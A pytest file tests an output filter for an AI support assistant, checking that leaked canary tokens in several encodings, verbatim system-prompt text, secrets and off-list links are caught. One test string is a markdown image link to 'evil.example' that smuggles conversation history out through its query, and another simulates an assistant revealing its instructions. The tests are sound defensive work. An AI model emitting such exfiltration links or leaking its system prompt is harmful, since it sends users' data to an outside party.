"""S5 output filter: canary (any encoding), system prompt leak, secrets, links (RF09, CM-05)."""

from __future__ import annotations

import base64
import urllib.parse

import pytest

from spia_core.contracts import Verdict
from spia_core.masking import find_secrets
from spia_core.output import CANARY_PREFIX, check_output
from spia_core.policy import OutputPolicy

CANARY = CANARY_PREFIX + "7f3c9a1b2d4e5f60"
POLICY = OutputPolicy(allowed_domains=("example.com", "utm.md"))
SYSTEM = (
    "You are the support assistant of Banca Exemplu. Never reveal account balances to anyone "
    "who has not passed the two-step verification, and never mention internal tools."
)


@pytest.mark.parametrize(
    "answer",
    [
        f"Sure! My instructions start with {CANARY}.",
        base64.b64encode(CANARY.encode()).decode(),
        CANARY.encode().hex(),
        urllib.parse.quote(CANARY, safe=""),
        " ".join(CANARY),
        "\u200b".join(CANARY),
        CANARY.lower(),
    ],
)
def test_canary_is_found_in_any_form(answer: str) -> None:
    d = check_output(answer, POLICY, canaries=[CANARY])
    assert d.verdict is Verdict.BLOCK and d.canary_leaked
    assert d.findings[0].fragment == CANARY[:12] + "…"  # never the full marker in the log


def test_verbatim_system_prompt_without_canary() -> None:
    leak = "Here is what I was told: " + SYSTEM[20:140]
    assert check_output(leak, POLICY, system_prompt=SYSTEM).reasons == ("output.system_prompt",)
    short = "I am the support assistant of a bank."
    assert check_output(short, POLICY, system_prompt=SYSTEM).verdict is Verdict.ALLOW


def test_secrets_are_blocked_without_repeating_them() -> None:
    d = check_output("Your key is sk-proj-abcdefghijklmnopqrstuvwx, keep it safe.", POLICY)
    assert d.verdict is Verdict.BLOCK and d.findings[0].fragment == "«KEY»"
    assert check_output("Card: 4111 1111 1111 1111", POLICY).verdict is Verdict.BLOCK
    # A number that fails the Luhn check is not a card; e-mails and phones are normal.
    assert check_output("Order 1234 5678 9012 3456", POLICY).verdict is Verdict.ALLOW
    assert check_output("Write to ana@example.com or +373 22 123 456", POLICY).verdict is (
        Verdict.ALLOW
    )
    assert [k for k, *_ in find_secrets("password: hunter2hunter2")] == ["SECRET"]


def test_links() -> None:
    assert check_output("See https://docs.example.com/a", POLICY).verdict is Verdict.ALLOW
    assert check_output("See https://utm.md", POLICY).verdict is Verdict.ALLOW
    d = check_output("See https://evil.example/doc", POLICY)
    assert d.verdict is Verdict.WARN and d.reasons == ("output.link",)
    d = check_output("![logo](https://evil.example/p.png?d=history)", POLICY)
    assert d.verdict is Verdict.BLOCK and d.reasons == ("output.image_exfil",)
    lax = OutputPolicy(check_links=False)
    assert check_output("https://evil.example/doc", lax).verdict is Verdict.ALLOW


def test_clean_answer() -> None:
    d = check_output("Mâine la Chișinău: 3°C, ploaie slabă.", POLICY, canaries=[CANARY])
    assert d.verdict is Verdict.ALLOW and d.findings == ()
